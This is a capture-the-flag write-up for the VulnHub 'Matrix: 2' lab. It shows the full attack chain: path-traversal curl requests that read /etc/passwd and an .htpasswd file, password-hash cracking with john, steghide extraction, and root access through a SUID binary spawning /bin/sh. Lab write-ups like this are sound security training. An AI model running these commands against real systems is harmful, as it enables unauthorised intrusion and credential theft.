# VulnHub - Matrix: 2 Writeup

---

## 1. Network Discovery

Network discovery was performed using netdiscover:

```
sudo netdiscover
```

Output:

```
Currently scanning: 192.168.15.0/16   |   Screen View: Unique Hosts

3 Captured ARP Req/Rep packets, from 3 hosts.   Total size: 184
_____________________________________________________________________________
IP              MAC Address           Count   Len   MAC Vendor
-----------------------------------------------------------------------------
192.168.10.1    52:55:c0:a8:0a:01      1       64    Unknown vendor
192.168.10.2    08:00:27:db:cd:ff      1       60    PCS Systemtechnik GmbH
192.168.10.7    08:00:27:36:6c:4b      1       60    PCS Systemtechnik GmbH
```

The target machine was identified as:

```
192.168.10.7
```

---

## 2. Full Port Scan

A full TCP port scan was performed:

```
nmap 192.168.10.7 -A -p-
```

### Open Ports Discovered

```
80/tcp    open  http        nginx 1.10.3
1337/tcp  open  ssl/http    nginx (Basic Auth)
12320/tcp open  ssl/http    ShellInABox
12321/tcp open  ssl/?
12322/tcp open  ssl/http    nginx
```

Important findings:

* Port 1337 requires HTTP Basic Authentication

<img width="499" height="290" alt="Screenshot From 2026-02-20 08-35-19" src="https://github.com/user-attachments/assets/244e825a-6097-4b5a-b01f-c94e1967661a" />

  
* Port 12322 exposes a robots.txt file

<img width="1916" height="868" alt="Screenshot From 2026-02-20 08-17-06" src="https://github.com/user-attachments/assets/13a7beeb-726b-42a8-a0b3-a50beb9522fc" />

  
* Port 12320 runs ShellInABox

<img width="713" height="362" alt="Screenshot From 2026-02-20 08-36-18" src="https://github.com/user-attachments/assets/bbfbda30-981b-45b1-8fab-47471e8f8997" />

---

## 3. Web Enumeration

### Port 1337

Requires authentication. No credentials available at this stage.

### Port 12320

ShellInABox login portal. Credentials unknown.

### Port 12322

robots.txt revealed:

```
Disallowed: /file_view.php
```

Accessing the page directly returned:

```
Error file parameter missing..!!!
```

This indicates the page expects a file parameter and may be vulnerable to Local File Inclusion (LFI).

---

## 4. Exploiting LFI

Attempt to read /etc/passwd:

```
curl -X POST -k https://192.168.10.7:12322/file_view.php -d "file=../../../../../../etc/passwd"
```

The vulnerability was confirmed.

Next, the nginx configuration file was retrieved:

```
curl -X POST -k https://192.168.10.7:12322/file_view.php -d "file=../../../../../../etc/nginx/sites-available/default"
```

Relevant output:

```
server {
    listen 1337 ssl;
    root /var/www/;

    auth_basic "Welcome to Matrix 2";
    auth_basic_user_file /var/www/p4ss/.htpasswd;
}
```

This revealed the authentication file location:

```
/var/www/p4ss/.htpasswd
```

Retrieve it:

```
curl -X POST -k https://192.168.10.7:12322/file_view.php -d "file=../../../../../../var/www/p4ss/.htpasswd"
```

Output:

```
Tr1n17y:$apr1$7tu4e5pd$hwluCxFYqn/IHVFcQ2wER0
```

---

## 5. Cracking the Hash

The hash type is Apache MD5 (md5crypt).

```
echo '$apr1$7tu4e5pd$hwluCxFYqn/IHVFcQ2wER0' > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

Result:

```
admin
```

Credentials obtained:

```
Username: Tr1n17y
Password: admin
```

---

## 6. Accessing Port 1337

Using the recovered credentials, authentication succeeded.

<img width="1918" height="868" alt="Screenshot From 2026-02-20 09-08-23" src="https://github.com/user-attachments/assets/c3423bad-2a07-4cac-9a36-6f3e0b067eec" />

Viewing the page source revealed a hidden image reference:

```
<!--img src="h1dd3n.jpg"-->
```

The image was downloaded for further analysis.

---

## 7. Steganography Analysis

The image was analyzed using steghide:

```
steghide extract -sf image.jpeg
```

Passphrase used:

```
n30
```

The passphrase was inferred from the highlighted "n30" string in the webpage source.

Extracted file:

```
n30.txt
```

Contents:

```
P4$$w0rd
```

---

## 8. Shell Access via Port 12320

Using the credentials:

```
Username: n30
Password: P4$$w0rd
```

Login to ShellInABox on port 12320 was successful.

---

## 9. Privilege Escalation

First, bash history was examined:

```
cat .bash_history
```

Interesting command discovered:

```
morpheus 'BEGIN {system("/bin/sh")}'
```

This suggests a SUID binary named morpheus vulnerable to command execution.

Execute:

```
sh
morpheus 'BEGIN {system("/bin/sh")}'
```

Verify privileges:

```
id
```

Output:

```
uid=1000(n30) gid=1000(n30) euid=0(root) groups=1000(n30)
```

Effective UID is root.

Confirm:

```
whoami
```

Output:

```
root
```

---

## 10. Capture the Flag

Navigate to root directory:

```
cd /root
ls
cat flag.txt
```
